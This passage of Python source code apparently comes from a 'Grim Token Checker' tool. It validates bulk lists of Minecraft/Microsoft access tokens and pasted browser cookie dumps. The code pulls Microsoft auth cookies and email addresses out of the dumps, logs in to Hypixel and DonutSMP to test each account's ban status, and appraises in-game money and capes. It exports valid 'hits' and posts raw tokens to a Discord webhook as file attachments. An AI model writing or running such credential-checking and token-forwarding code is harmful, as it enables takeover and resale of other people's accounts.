    sig_src = f"{category}|{display_name}|{account_id}|{hyp_tag}|{don_tag}|{money_val}|{bool(token and attach_token_file)}|{batch_stats}"
    sig_hash = hashlib.sha256(sig_src.encode("utf-8")).hexdigest()
    now = time.time()
    if _LAST_WEBHOOK_DEDUP["sig"] == sig_hash and (now - _LAST_WEBHOOK_DEDUP["ts"]) < 6.0:
        return True, "Duplicate webhook skipped."

    def _status_badge(tag):
        if tag == "UNBANNED":
            return f"{em['unbanned']} **UNBANNED**"
        if tag == "BLOCKED":
            return f"{em['blocked']} **BLOCKED**"
        if tag == "BANNED":
            return f"{em['banned']} **BANNED**"
        if tag == "IDLE":
            return "**NOT CHECKED**"
        return f"{em['warning']} **{tag}**"

    accent_color = 0x4F46E5
    if hyp_tag == "UNBANNED" or don_tag == "UNBANNED":
        accent_color = 0x10B981
    elif hyp_tag == "BANNED" and don_tag == "BANNED":
        accent_color = 0xEF4444
    elif hyp_tag in ("BLOCKED", "BANNED") or don_tag in ("BLOCKED", "BANNED"):
        accent_color = 0xF97316

    raw_uuid = (account_id or "").replace("-", "")
    avatar_url = f"https://mc-heads.net/avatar/{raw_uuid}/256" if raw_uuid else "https://mc-heads.net/avatar/Steve/256"

    # Build file attachments list
    files_to_send = []
    attachments_meta = []
    file_components = []

    token_fname = None
    if attach_token_file and token and display_name:
        token_fname = _sanitize_filename(display_name)
        token_file_bytes = (
            f"Username: {display_name}\n"
            f"UUID: {account_id or '—'}\n"
            f"Hypixel: [{hyp_tag}] {hyp_raw}\n"
            f"DonutSMP: [{don_tag}] {don_raw}\n"
            f"Capes ({len(cape_names)}): {', '.join(cape_names) if cape_names else 'None'}\n"
            f"Donut Money: {money_val}\n"
            f"Checked At: {time.strftime('%Y-%m-%d %H:%M:%S UTC', time.gmtime())}\n"
            f"----------------------------------------\n"
            f"{token}\n"
        ).encode("utf-8")
        attachments_meta.append({"id": len(files_to_send), "filename": token_fname})
        files_to_send.append((token_fname, token_file_bytes))
        file_components.append({"type": 10, "content": f"{em['file']} `{token_fname}`"})
        file_components.append({"type": 13, "file": {"url": f"attachment://{token_fname}"}})

    if cape_names:
        attachments_meta.append({"id": len(files_to_send), "filename": "capes.txt"})
        files_to_send.append(("capes.txt", capes_txt.encode("utf-8")))
        file_components.append({"type": 10, "content": f"{em['capes']} `capes.txt` ({len(cape_names)} capes)"})
        file_components.append({"type": 13, "file": {"url": "attachment://capes.txt"}})

    # Assemble short, clean, aesthetic CV2 Container children
    cape_preview = ", ".join(cape_names[:5]) + ("..." if len(cape_names) > 5 else "") if cape_names else "None"
    money_line = f"`{money_val}`" + (f" • `{shards_val}` shards" if shards_val not in ("—", "Unavailable") else "")

    header_lines = f"### {em['title']} ɢʀɪᴍ ᴛᴏᴋᴇɴ • `{display_name or category}`\n"
    if account_id:
        header_lines += f"-# {category} • `{account_id}`"
    else:
        header_lines += f"-# {category} • {account_status}"

    container_children = [
        {
            "type": 9,
            "components": [
                {"type": 10, "content": header_lines},
            ],
            "accessory": {
                "type": 11,
                "media": {"url": avatar_url},
                "description": f"{display_name or 'Grim'} avatar",
            },
        }
    ]

    info_lines = []
    if hyp_res or don_res:
        info_lines.append(f"{em['hypixel']} **Hypixel:** {_status_badge(hyp_tag)}\n> `{hyp_clean}`")
        info_lines.append(f"{em['donut']} **DonutSMP:** {_status_badge(don_tag)}\n> `{don_clean}`")
    if display_name:
        info_lines.append(f"{em['capes']} **Capes ({len(cape_names)}):** `{cape_preview}` • {em['money']} **Donut:** {money_line}")
    if isinstance(batch_stats, dict):
        info_lines.append(
            f"**Batch:** `{batch_stats.get('processed', 0)}` total • "
            f"`{batch_stats.get('success', 0)}` valid • `{batch_stats.get('failed', 0)}` failed"
        )

    if info_lines:
        container_children.append({"type": 14, "divider": True, "spacing": 1})
        container_children.append({"type": 10, "content": "\n".join(info_lines)})

    if file_components:
        container_children.append({"type": 14, "divider": True, "spacing": 1})
        container_children.extend(file_components)

    container_children.append(
        {
            "type": 10,
            "content": f"-# {APP_TITLE} v{APP_VERSION} • {OWNER_NAME} ({OWNER_DISCORD_USER})",
        }
    )

    cv2_payload = {
        "username": "Grim Token",
        "avatar_url": avatar_url,
        "flags": 32768,  # IS_COMPONENTS_V2 (1 << 15)
        "components": [
            {
                "type": 17,
                "accent_color": accent_color,
                "components": container_children,
            }
        ],
    }
    if attachments_meta:
        cv2_payload["attachments"] = attachments_meta

    cv2_url = _with_query_param(url, "with_components", "true")

    try:
        if files_to_send:
            body, ct = _build_multipart_files(cv2_payload, files_to_send)
            status, resp_body = _http_request(cv2_url, headers={"Content-Type": ct}, data=body, method="POST")
        else:
            body = json.dumps(cv2_payload, ensure_ascii=False).encode("utf-8")
            status, resp_body = _http_request(cv2_url, headers={"Content-Type": "application/json"}, data=body, method="POST")

        if status in (200, 204):
            _LAST_WEBHOOK_DEDUP["sig"] = sig_hash
            _LAST_WEBHOOK_DEDUP["ts"] = now
            sent_label = f"CV2 + {token_fname}" if token_fname else "CV2 panel sent!"
            return True, sent_label

        # Automatic fallback if webhook endpoint rejects CV2 flag
        fb_lines = [
            f"### {em['title']} ɢʀɪᴍ ᴛᴏᴋᴇɴ • `{display_name or category}`",
            f"**UUID:** `{account_id}`" if account_id else f"**Category:** `{category}`",
        ]
        if hyp_res or don_res:
            fb_lines.append(f"{em['hypixel']} **Hypixel** — {_status_badge(hyp_tag)}\n> `{hyp_clean}`")
            fb_lines.append(f"{em['donut']} **DonutSMP** — {_status_badge(don_tag)}\n> `{don_clean}`")
        if display_name:
            fb_lines.append(f"{em['capes']} **Capes ({len(cape_names)}):** `{', '.join(cape_names[:6]) or 'None'}`")
            fb_lines.append(f"{em['money']} **Donut Money:** `{money_val}`")
        fb_lines.append(f"-# Grim Token v{APP_VERSION} • {OWNER_NAME}")

        fb_payload = {
            "username": "Grim Token",
            "avatar_url": avatar_url,
            "content": "\n".join(fb_lines),
        }
        if attachments_meta:
            fb_payload["attachments"] = attachments_meta
            fb_body, fb_ct = _build_multipart_files(fb_payload, files_to_send)
            fb_status, _ = _http_request(url, headers={"Content-Type": fb_ct}, data=fb_body, method="POST")
        else:
            fb_body = json.dumps(fb_payload, ensure_ascii=False).encode("utf-8")
            fb_status, _ = _http_request(url, headers={"Content-Type": "application/json"}, data=fb_body, method="POST")

        if fb_status in (200, 204):
            _LAST_WEBHOOK_DEDUP["sig"] = sig_hash
            _LAST_WEBHOOK_DEDUP["ts"] = now
            return True, f"Sent {token_fname or 'report'} (fallback)!"
        return False, scrub_secrets(f"Webhook HTTP {status}: {resp_body[:100]}", [url, token])
    except LoginError as err:
        return False, scrub_secrets(str(err), [url, token])


# ===================== PURE PYTHON RSA =====================
def _read_der_tlv(data, pos):
    tag = data[pos]
    pos += 1
    length = data[pos]
    pos += 1
    if length & 0x80:
        nbytes = length & 0x7F
        length = int.from_bytes(data[pos:pos + nbytes], "big")
        pos += nbytes
    return tag, data[pos:pos + length], pos + length


def _parse_rsa_pubkey_der(der):
    _, seq, _ = _read_der_tlv(der, 0)
    _, _, pos = _read_der_tlv(seq, 0)
    _, bitstr, _ = _read_der_tlv(seq, pos)
    _, rsa_seq, _ = _read_der_tlv(bitstr[1:], 0)
    _, n_bytes, pos2 = _read_der_tlv(rsa_seq, 0)
    _, e_bytes, _ = _read_der_tlv(rsa_seq, pos2)
    return int.from_bytes(n_bytes, "big"), int.from_bytes(e_bytes, "big")


def rsa_encrypt_pkcs1(pubkey_der, message):
    n, e = _parse_rsa_pubkey_der(pubkey_der)
    k = (n.bit_length() + 7) // 8
    ps_len = k - len(message) - 3
    ps = bytearray()
    while len(ps) < ps_len:
        b = os.urandom(1)[0]
        if b != 0:
            ps.append(b)
    em = b"\x00\x02" + bytes(ps) + b"\x00" + message
    return pow(int.from_bytes(em, "big"), e, n).to_bytes(k, "big")


# ===================== MINECRAFT & DONUTSMP API ENGINE =====================
def pack_varint(val):
    out = bytearray()
    val &= 0xFFFFFFFF
    while True:
        byte = val & 0x7F
        val >>= 7
        out.append(byte | (0x80 if val else 0))
        if not val:
            break
    return bytes(out)


def pack_string(s):
    b = s.encode("utf-8")
    return pack_varint(len(b)) + b


def unpack_varint_buf(buf, pos):
    num = 0
    for i in range(5):
        b = buf[pos]
        pos += 1
        num |= (b & 0x7F) << (7 * i)
        if not (b & 0x80):
            return num, pos
    raise LoginError("Malformed VarInt from server.")


def unpack_string_buf(buf, pos):
    length, pos = unpack_varint_buf(buf, pos)
    return buf[pos:pos + length].decode("utf-8", errors="replace"), pos + length


def mc_server_hash(server_id, shared_secret, pubkey_der):
    digest = hashlib.sha1(server_id.encode("ascii") + shared_secret + pubkey_der).digest()
    val = int.from_bytes(digest, "big", signed=True)
    return f"-{abs(val):x}" if val < 0 else f"{val:x}"


def parse_chat_json(raw_json):
    try:
        obj = json.loads(raw_json)
    except ValueError:
        return raw_json
    parts = []

    def walk(node):
        if isinstance(node, str):
            parts.append(node)
        elif isinstance(node, dict):
            if isinstance(node.get("text"), str):
                parts.append(node["text"])
            if isinstance(node.get("translate"), str):
                parts.append(node["translate"])
            for extra in node.get("extra", []):
                walk(extra)
        elif isinstance(node, list):
            for item in node:
                walk(item)

    walk(obj)
    text = re.sub(r"§.", "", "".join(parts))
    return " ".join(line.strip() for line in text.splitlines() if line.strip())


def format_uuid(hex_id):
    h = hex_id.replace("-", "")
    if len(h) != 32:
        raise LoginError("Profile returned a malformed UUID.")
    return f"{h[0:8]}-{h[8:12]}-{h[12:16]}-{h[16:20]}-{h[20:32]}"


def fetch_profile(token):
    """Fetch Mojang profile (display name, UUID, and capes list)."""
    status, body = _http_request(
        PROFILE_URL,
        headers={"Authorization": f"Bearer {token}", "Accept": "application/json"},
    )
    if status in (401, 403):
        raise LoginError("Authorization rejected (invalid or expired).")
    if status != 200:
        raise LoginError(f"Mojang API HTTP {status}.")
    try:
        data = json.loads(body)
        capes = []
        for c in data.get("capes", []) or []:
            if isinstance(c, dict):
                alias = (c.get("alias") or c.get("id") or "").strip()
                if alias:
                    capes.append(alias)
        return data["name"], format_uuid(data["id"]), capes
    except (ValueError, KeyError, TypeError):
        raise LoginError("Unexpected response from Mojang API.") from None


# ===================== 15-SLOT DONUTSMP MULTI-API AUTO-FAILOVER ENGINE =====================
_DONUT_SLOT_COOLDOWNS = {}
_DONUT_LAST_ACTIVE_SLOT = {"name": "None", "slot_id": 0}


def _parse_shorthand_number(val):
    """Parse raw numbers or shorthand strings like '$2.8T', '17.3K', '1.5M' into float."""
    if val is None or val == "":
        return None
    if isinstance(val, (int, float)):
        return float(val)
    s = str(val).replace(",", "").replace("$", "").strip()
    m = re.match(r"^(-?[0-9]+(?:\.[0-9]+)?)\s*([kKmMbBtT])?$", s)
    if not m:
        return None
    num = float(m.group(1))
    suf = (m.group(2) or "").lower()
    mult = {"k": 1e3, "m": 1e6, "b": 1e9, "t": 1e12}.get(suf, 1.0)
    return num * mult


def _extract_stats_from_json(obj):
    """Extract money & shards from official DonutSMP, DonutStats.org, or custom JSON payloads."""
    if not isinstance(obj, dict):
        return None, None
    # Unwrap common wrapper keys
    candidates = [obj]
    for k in ("result", "data", "player", "stats"):
        sub = obj.get(k)
        if isinstance(sub, dict):
            candidates.append(sub)
            if isinstance(sub.get("stats"), dict):
                candidates.append(sub["stats"])

    money_val = None
    shards_val = None
    for d in candidates:
        if money_val is None:
            for mk in ("money", "balance", "bal", "coins"):
                if d.get(mk) is not None:
                    money_val = _parse_shorthand_number(d.get(mk))
                    if money_val is not None:
                        break
        if shards_val is None:
            for sk in ("shards", "shard"):
                if d.get(sk) is not None:
                    shards_val = _parse_shorthand_number(d.get(sk))
                    if shards_val is not None:
                        break
    return money_val, shards_val


def _extract_stats_from_html(html_text):
    """Extract money & shards from public keyless DonutSMP tracker HTML pages."""
    if not html_text:
        return None, None
    # Strip HTML tags for clean text pattern matching
    plain = re.sub(r"<[^>]+>", " ", html_text)
    plain = " ".join(plain.split())
    money_m = re.search(r"Money\s*[:\-]?\s*\$?\s*([0-9][0-9,\.]*\s*[kKmMbBtT]?)", plain, re.I)
    shards_m = re.search(r"Shards?\s*[:\-]?\s*([0-9][0-9,\.]*\s*[kKmMbBtT]?)", plain, re.I)
    money_val = _parse_shorthand_number(money_m.group(1)) if money_m else None
    shards_val = _parse_shorthand_number(shards_m.group(1)) if shards_m else None
    return money_val, shards_val


_DONUT_ROTATE_IDX = {"i": 0}


def build_donut_api_slots(pool_cfg=None):
    """Return the built-in rotating DonutSMP API slots."""
    return list(BUILTIN_DONUT_APIS)


def fetch_donut_stats(username, pool_or_key=None, force_all=False):
    """Query DonutSMP stats by rotating through BUILTIN_DONUT_APIS with 60s cooldown skipping."""
    if not username:
        return {"available": False, "money_raw": None, "money_fmt": "Unavailable", "shards_fmt": "—", "source": "None", "tried": 0}

    slots = list(BUILTIN_DONUT_APIS)
    if not slots:
        return {"available": False, "money_raw": None, "money_fmt": "Unavailable", "shards_fmt": "—", "source": "No APIs", "tried": 0}

    # Rotate starting slot so load is spread across APIs
    start = _DONUT_ROTATE_IDX["i"] % len(slots)
    ordered = slots[start:] + slots[:start]

    now = time.time()
    tried = 0
    encoded_user = urllib.parse.quote(username)

    for offset, slot in enumerate(ordered):
        sid = slot["slot"]
        if not force_all and now < _DONUT_SLOT_COOLDOWNS.get(sid, 0.0):
            continue

        tried += 1
        req_url = slot["url"].replace("{user}", encoded_user).replace("{username}", encoded_user)

        try:
            status, body = _http_request(req_url, headers=slot["headers"])
        except LoginError:
            _DONUT_SLOT_COOLDOWNS[sid] = time.time() + DONUT_API_COOLDOWN_SEC
            continue

        if status in (401, 403, 429) or status >= 500:
            _DONUT_SLOT_COOLDOWNS[sid] = time.time() + DONUT_API_COOLDOWN_SEC
            continue
        if status != 200 or not body:
            continue

        money_raw, shards_raw = None, None
        kind = slot["kind"]
        if kind in ("json", "auto"):
            try:
                obj = json.loads(body)
                if isinstance(obj, dict) and obj.get("ok") is False:
                    continue
                money_raw, shards_raw = _extract_stats_from_json(obj)
            except ValueError:
                pass
        if money_raw is None and kind in ("html", "auto"):
            money_raw, shards_raw = _extract_stats_from_html(body)

        if money_raw is not None:
            _DONUT_SLOT_COOLDOWNS.pop(sid, None)
            _DONUT_LAST_ACTIVE_SLOT["name"] = slot["name"]
            _DONUT_LAST_ACTIVE_SLOT["slot_id"] = sid
            _DONUT_ROTATE_IDX["i"] = (start + offset + 1) % len(slots)
            return {
                "available": True,
                "money_raw": money_raw,
                "money_fmt": format_donut_money(money_raw),
                "shards_fmt": format_donut_money(shards_raw) if shards_raw is not None else "—",
                "source": slot["name"],
                "tried": tried,
            }

    return {
        "available": False,
        "money_raw": None,
        "money_fmt": "Unavailable",
        "shards_fmt": "—",
        "source": f"All {tried} APIs unavailable",
        "tried": tried,
    }


def mojang_join_server(token, raw_uuid, server_hash):
    """Authenticate Minecraft server join with standard Java client headers to avoid Mojang WAF 403."""
    clean_uuid = (raw_uuid or "").replace("-", "").lower()
    payload = json.dumps({
        "accessToken": (token or "").strip(),
        "selectedProfile": clean_uuid,
        "serverId": server_hash,
    }).encode("utf-8")

    # Mojang sessionserver WAF often rejects custom User-Agents with HTTP 403; use standard Java/MC headers
    user_agents = [
        "Java/17.0.10",
        "Minecraft/1.21.4",
    ]
    last_status = 0
    last_body = ""
    for ua in user_agents:
        status, body = _http_request(
            SESSION_JOIN_URL,
            headers={
                "User-Agent": ua,
                "Content-Type": "application/json; charset=utf-8",
                "Accept": "*/*",
                "Content-Length": str(len(payload)),
            },
            data=payload,
            method="POST",
        )
        if status in (200, 204):
            return
        last_status, last_body = status, body
        if status != 403:
            break

    # Parse exact Mojang error message so user sees the real reason (e.g. multiplayer disabled vs expired token)
    detail = ""
    try:
        err_obj = json.loads(last_body or "{}")
        err_name = err_obj.get("error", "")
        err_msg = err_obj.get("errorMessage", "")
        if "InsufficientPrivileges" in err_name or "multiplayer" in err_msg.lower():
            detail = "Xbox multiplayer disabled or Mojang global ban"
        elif "InvalidCredentials" in err_name or "Invalid token" in err_msg:
            detail = "Token expired or revoked"
        elif err_msg:
            detail = err_msg[:100]
        elif err_name:
            detail = err_name
    except ValueError:
        if "cloudfront" in (last_body or "").lower() or "<html" in (last_body or "").lower():
            detail = "IP temporarily blocked by Mojang WAF (try different network)"

    msg = f"Mojang session join rejected (HTTP {last_status}: {detail})." if detail else f"Mojang session join rejected (HTTP {last_status})."
    raise LoginError(msg)


class MCConn:
    def __init__(self, sock):
        self.sock = sock
        self.cipher = None
        self.threshold = -1

    def _recv_exact(self, n):
        buf = bytearray()
        while len(buf) < n:
            chunk = self.sock.recv(n - len(buf))
            if not chunk:
                raise LoginError("Connection closed by server.")
            if self.cipher:
                chunk = self.cipher.decrypt(chunk)
            buf.extend(chunk)
        return bytes(buf)

    def _recv_varint(self):
        num = 0
        for i in range(5):
            b = self._recv_exact(1)[0]
            num |= (b & 0x7F) << (7 * i)
            if not (b & 0x80):
                return num
        raise LoginError("VarInt too big.")

    def send_packet(self, packet_id, payload=b""):
        body = pack_varint(packet_id) + payload
        if self.threshold >= 0:
            if len(body) >= self.threshold:
                comp = zlib.compress(body)
                data = pack_varint(len(body)) + comp
            else:
                data = pack_varint(0) + body
        else:
            data = body
        packet = pack_varint(len(data)) + data
        if self.cipher:
            packet = self.cipher.encrypt(packet)
        self.sock.sendall(packet)

    def recv_packet(self):
        pkt_len = self._recv_varint()
        raw = self._recv_exact(pkt_len)
        pos = 0
        if self.threshold >= 0:
            data_len, pos = unpack_varint_buf(raw, pos)
            raw = zlib.decompress(raw[pos:]) if data_len > 0 else raw[pos:]
            pos = 0
        pkt_id, pos = unpack_varint_buf(raw, pos)
        return pkt_id, raw[pos:]


def ping_server_info(host, port):
    t0 = time.perf_counter()
    try:
        sock = socket.create_connection((host, port), timeout=5)
        sock.settimeout(5)
    except OSError:
        return None, None
    conn = MCConn(sock)
    try:
        conn.send_packet(0x00, pack_varint(769) + pack_string(host) + struct.pack(">H", port) + pack_varint(1))
        conn.send_packet(0x00, b"")
        pkt_id, data = conn.recv_packet()
        ms = int((time.perf_counter() - t0) * 1000)
        if pkt_id == 0x00:
            status_json, _ = unpack_string_buf(data, 0)
            proto = json.loads(status_json).get("version", {}).get("protocol")
            if isinstance(proto, int) and proto > 0:
                return proto, ms
        return None, ms
    except Exception:
        return None, None
    finally:
        try:
            sock.close()
        except Exception:
            pass


def classify_disconnect(reason):
    low = (reason or "").lower()
    if any(w in low for w in ("blocked", "security-block", "security alert", "suspicious activity", "compromised", "block id")):
        return "BLOCKED"
    if any(w in low for w in ("ban", "permanently", "temporarily", "suspended", "blacklist", "watchdog")):
        return "BANNED"
    if any(w in low for w in ("version", "outdated", "cannot be used", "unsupported", "recommend using")):
        return "VERSION"
    if any(w in low for w in ("already online", "already connected", "already logged")):
        return "ONLINE"
    if any(w in low for w in ("throttle", "too fast", "wait before", "try again")):
        return "THROTTLE"
    return "KICKED"


def _attempt_login(host, port, name, uuid_str, token, proto):
    raw_uuid = uuid_str.replace("-", "")
    uuid_bytes = bytes.fromhex(raw_uuid)
    try:
        sock = socket.create_connection((host, port), timeout=TIMEOUT_SECONDS)
        sock.settimeout(TIMEOUT_SECONDS)
    except OSError as err:
        return "ERROR", f"Could not connect: {err}"

    conn = MCConn(sock)
    try:
        conn.send_packet(0x00, pack_varint(proto) + pack_string(host) + struct.pack(">H", port) + pack_varint(2))
        if proto >= 764:
            conn.send_packet(0x00, pack_string(name) + uuid_bytes)
        else:
            conn.send_packet(0x00, pack_string(name) + b"\x01" + uuid_bytes)

        while True:
            pkt_id, data = conn.recv_packet()
            if pkt_id == 0x00:
                reason_json, _ = unpack_string_buf(data, 0)
                reason = parse_chat_json(reason_json)
                return classify_disconnect(reason), reason
            elif pkt_id == 0x01:
                pos = 0
                server_id, pos = unpack_string_buf(data, pos)
                pub_len, pos = unpack_varint_buf(data, pos)
                pubkey_der = data[pos:pos + pub_len]
                pos += pub_len
                tok_len, pos = unpack_varint_buf(data, pos)
                verify_token = data[pos:pos + tok_len]

                shared_secret = os.urandom(16)
                mojang_join_server(token, raw_uuid, mc_server_hash(server_id, shared_secret, pubkey_der))
                enc_secret = rsa_encrypt_pkcs1(pubkey_der, shared_secret)
                enc_token = rsa_encrypt_pkcs1(pubkey_der, verify_token)
                conn.send_packet(0x01, pack_varint(len(enc_secret)) + enc_secret + pack_varint(len(enc_token)) + enc_token)
                conn.cipher = AES128CFB8(shared_secret)
            elif pkt_id == 0x02:
                return "UNBANNED", f"Login accepted (proto {proto})."
            elif pkt_id == 0x03:
                threshold, _ = unpack_varint_buf(data, 0)
                conn.threshold = threshold
            elif pkt_id == 0x04:
                msg_id, _ = unpack_varint_buf(data, 0)
                conn.send_packet(0x02, pack_varint(msg_id) + b"\x00")
            else:
                return "ERROR", f"Unexpected packet 0x{pkt_id:02x}"
    except (LoginError, socket.timeout, OSError, zlib.error) as err:
        return "ERROR", str(err)
    finally:
        try:
            sock.close()
        except Exception:
            pass


def smart_check_server(label, host, port, name, uuid_str, token, on_progress=None):
    protocols = []
    detected, ping_ms = ping_server_info(host, port)
    if detected:
        protocols.append(detected)
    for p in FALLBACK_PROTOCOLS:
        if p not in protocols:
            protocols.append(p)

    meta = f"{ping_ms}ms" if ping_ms is not None else "—"
    last_tag, last_detail = "ERROR", "No response."
    for proto in protocols:
        online_retries = 0
        throttle_retries = 0
        while True:
            if on_progress:
                on_progress(f"Checking {label} (proto {proto}, {meta})...")
            tag, detail = _attempt_login(host, port, name, uuid_str, token, proto)
            last_tag, last_detail = tag, detail
            if tag in ("BANNED", "BLOCKED", "UNBANNED"):
                return tag, detail, proto, meta
            if tag == "VERSION":
                break
            if tag == "ONLINE":
                if online_retries < MAX_ONLINE_RETRIES:
                    online_retries += 1
                    if on_progress:
                        on_progress(f"Proxy active, retry {online_retries}/{MAX_ONLINE_RETRIES}...")
                    time.sleep(RETRY_DELAY_SECONDS)
                    continue
                return "UNBANNED", f"Account is currently online on {label} (not banned).", proto, meta
            if tag == "THROTTLE":
                if throttle_retries < 2:
                    throttle_retries += 1
                    time.sleep(RETRY_DELAY_SECONDS + 1)
                    continue
                return "KICKED", detail, proto, meta
            return tag, detail, proto, meta
    return last_tag, last_detail, protocols[-1], meta


def parse_tokens_from_text(raw_text):
    seen = set()
    out = []
    for line in (raw_text or "").splitlines():
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        if s not in seen:
            seen.add(s)
            out.append(s)
    return out


def build_clean_hits_export(results_list):
    """Export ONLY valid hit tokens from bulk check, strictly 1 token per line, nothing else."""
    seen = set()
    lines = []
    for item in (results_list or []):
        if not isinstance(item, dict) or not item.get("ok"):
            continue
        tok = (item.get("token") or "").strip()
        if tok and tok not in seen:
            seen.add(tok)
            lines.append(tok)
    return "\n".join(lines) + ("\n" if lines else "")


def build_clean_vault_tokens_export(entries_list):
    """Export tokens from Saved Vault entries strictly 1 token per line, nothing else."""
    seen = set()
    lines = []
    for entry in (entries_list or []):
        if not isinstance(entry, dict):
            continue
        tok = (entry.get("token") or "").strip()
        if tok and tok not in seen:
            seen.add(tok)
            lines.append(tok)
    return "\n".join(lines) + ("\n" if lines else "")


def build_bulk_full_report(results_list):
    """Build a detailed human-readable bulk check report (separate from clean hits.txt)."""
    hits = [r for r in (results_list or []) if isinstance(r, dict) and r.get("ok")]
    if not hits:
        return ""
    out = [f"Grim Token Checker v{APP_VERSION} - Full Bulk Report ({len(hits)} hits)", "=" * 54]
    for i, r in enumerate(hits, 1):
        capes_str = ", ".join(r.get("capes") or []) or "None"
        out.append(
            f"{i}. {r.get('name', 'Unknown')} | UUID: {r.get('uuid', '—')} | "
            f"Capes ({len(r.get('capes') or [])}): {capes_str} | Donut: {r.get('money', 'Unavailable')}"
        )
    return "\n".join(out) + "\n"


def save_text_to_local_fallback(filename, text_data):
    """Save text to a writable folder (Android Download/GrimTokenChecker or ~/Downloads/GrimTokenChecker)."""
    candidates = [
        "/storage/emulated/0/Download/GrimTokenChecker",
        "/sdcard/Download/GrimTokenChecker",
        os.path.join(os.path.expanduser("~"), "Downloads", "GrimTokenChecker"),
        os.path.join(os.path.expanduser("~"), "GrimTokenChecker_Exports"),
        os.path.join(os.getcwd(), "exports"),
    ]
    last_err = None
    for folder in candidates:
        try:
            os.makedirs(folder, exist_ok=True)
            out_path = os.path.join(folder, filename)
            with open(out_path, "w", encoding="utf-8") as fh:
                fh.write(text_data)
            return out_path, None
        except Exception as err:
            last_err = err
    return None, str(last_err or "No writable export folder available")



# ===================== MINECRAFT NETSCAPE COOKIE CHECKER ENGINE (v7.7 Bulletproof SISU) =====================
MC_XBOX_LOGIN_URL = "https://api.minecraftservices.com/authentication/login_with_xbox"
MC_ENTITLEMENTS_URL = "https://api.minecraftservices.com/entitlements/mcstore"
XBL_AUTH_URL = "https://user.auth.xboxlive.com/user/authenticate"
XSTS_AUTH_URL = "https://xsts.auth.xboxlive.com/xsts/authorize"
COOKIE_FIREFOX_UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:122.0) Gecko/20100101 Firefox/122.0"


def parse_netscape_cookies(raw_text):
    """Parse Netscape tab-separated (or whitespace-separated / JSON) cookie text.

    Returns (cookies_list, meta_dict) including extracted login.live.com __Host-MSAAUTHP.
    """
    text = (raw_text or "").strip()
    if not text:
        return [], {"email": "", "locale": "", "country": "", "has_auth": False, "msauth": "", "count": 0}

    cookies = []
    if text.startswith("[") and text.endswith("]"):
        try:
            arr = json.loads(text)
            if isinstance(arr, list):
                for c in arr:
                    if isinstance(c, dict) and c.get("name") and c.get("domain"):
                        dom = str(c["domain"]).strip()
                        cookies.append({
                            "domain": dom,
                            "flag": dom.startswith("."),
                            "path": str(c.get("path") or "/"),
                            "secure": bool(c.get("secure", True)),
                            "expires": int(float(c.get("expirationDate") or c.get("expires") or 0) or 0),
                            "name": str(c["name"]).strip(),
                            "value": str(c.get("value") or "").strip(),
                        })
        except Exception:
            pass

    if not cookies:
        for raw_line in text.splitlines():
            line = raw_line.strip()
            if not line:
                continue
            if line.startswith("#HttpOnly_"):
                line = line[len("#HttpOnly_"):]
            elif line.startswith("#"):
                continue

            parts = line.split("\t")
            if len(parts) < 7:
                parts = re.split(r"\s+", line, maxsplit=6)
            if len(parts) < 7:
                continue

            dom, flag_s, path_s, sec_s, exp_s, name_s, val_s = parts[:7]
            dom = dom.strip()
            name_s = name_s.strip()
            val_s = val_s.strip()
            if len(val_s) >= 2 and val_s[0] == '"' and val_s[-1] == '"':
                val_s = val_s[1:-1].strip()
            if not dom or not name_s:
                continue
            try:
                exp_int = int(float(exp_s.strip())) if exp_s.strip() else 0
            except ValueError:
                exp_int = 0
            cookies.append({
                "domain": dom,
                "flag": flag_s.strip().upper() == "TRUE",
                "path": path_s.strip() or "/",
                "secure": sec_s.strip().upper() == "TRUE",
                "expires": exp_int,
                "name": name_s,
                "value": val_s,
            })

    email = ""
    locale = ""
    country = ""
    msauth = ""
    msauth_fallback = ""

    for c in cookies:
        dom_low = c["domain"].lower()
        nm = c["name"]
        val = c["value"]
        if "login.live.com" in dom_low:
            if nm == "__Host-MSAAUTHP" and val and val.lower() != "disabled":
                msauth = val
            elif nm == "__Host-MSAAUTH" and val and val.lower() != "disabled" and not msauth_fallback:
                msauth_fallback = val
        elif nm == "__Host-MSAAUTHP" and val and val.lower() != "disabled" and not msauth_fallback:
            msauth_fallback = val

        if nm in ("MSPPre", "JSHP") and not email:
            dec = urllib.parse.unquote(val)
            m_em = re.search(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}", dec)
            if m_em:
                email = m_em.group(0)
        elif nm == "mkt" and not locale:
            locale = val
        elif nm == "MSCC" and not country:
            m_cc = re.search(r"-([A-Z]{2})$", val)
            if m_cc:
                country = m_cc.group(1)

    final_msauth = msauth or msauth_fallback
    return cookies, {
        "email": email,
        "locale": locale,
        "country": country,
        "has_auth": bool(final_msauth),
        "msauth": final_msauth,
        "count": len(cookies),
    }


def split_bulk_cookie_blocks(raw_text, default_label="Pasted Cookie"):
    """Split pasted text containing 1 or more Netscape cookie blocks into a list of queue dicts."""
    text = (raw_text or "").strip()
    if not text:
        return []

    if re.search(r"(?m)^(?:={3,}|-{5,}|#{3,})\s*$", text):
        raw_blocks = re.split(r"(?m)^(?:={3,}|-{5,}|#{3,})\s*$", text)
    elif len(re.findall(r"(?im)^#\s*Netscape HTTP Cookie File", text)) > 1:
        raw_blocks = re.split(r"(?im)(?=^#\s*Netscape HTTP Cookie File)", text)
    else:
        raw_blocks = [text]

    out = []
    seen_hashes = set()
    for idx, blk in enumerate(raw_blocks, 1):
        b = blk.strip()
        if not b:
            continue
        cks, meta = parse_netscape_cookies(b)
        if not cks:
            continue
        sig = hashlib.sha256(b.encode("utf-8", errors="ignore")).hexdigest()[:16]
        if sig in seen_hashes:
            continue
        seen_hashes.add(sig)
        lbl = meta.get("email") or f"{default_label} #{idx}"
        out.append({"label": lbl, "raw_cookie": b, "email": meta.get("email", ""), "cookie_count": len(cks)})
    return out


class _NoRedirectHandler(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


class _HopCookieJar:
    """Preserves initial cookies + absorbs Set-Cookie across SISU/Live/Xbox redirects."""
    def __init__(self, initial_cookies=None):
        self.items = []
        for c in (initial_cookies or []):
            self.items.append({
                "domain": (c.get("domain") or "").lower().strip(),
                "path": c.get("path") or "/",
                "name": (c.get("name") or "").strip(),
                "value": (c.get("value") or "").strip(),
            })

    def _matches(self, cdom, host):
        cd = cdom.lstrip(".").lower()
        h = host.lower()
        if not cd or not h:
            return False
        return h == cd or h.endswith("." + cd)

    def header_for(self, url):
        p = urllib.parse.urlparse(url)
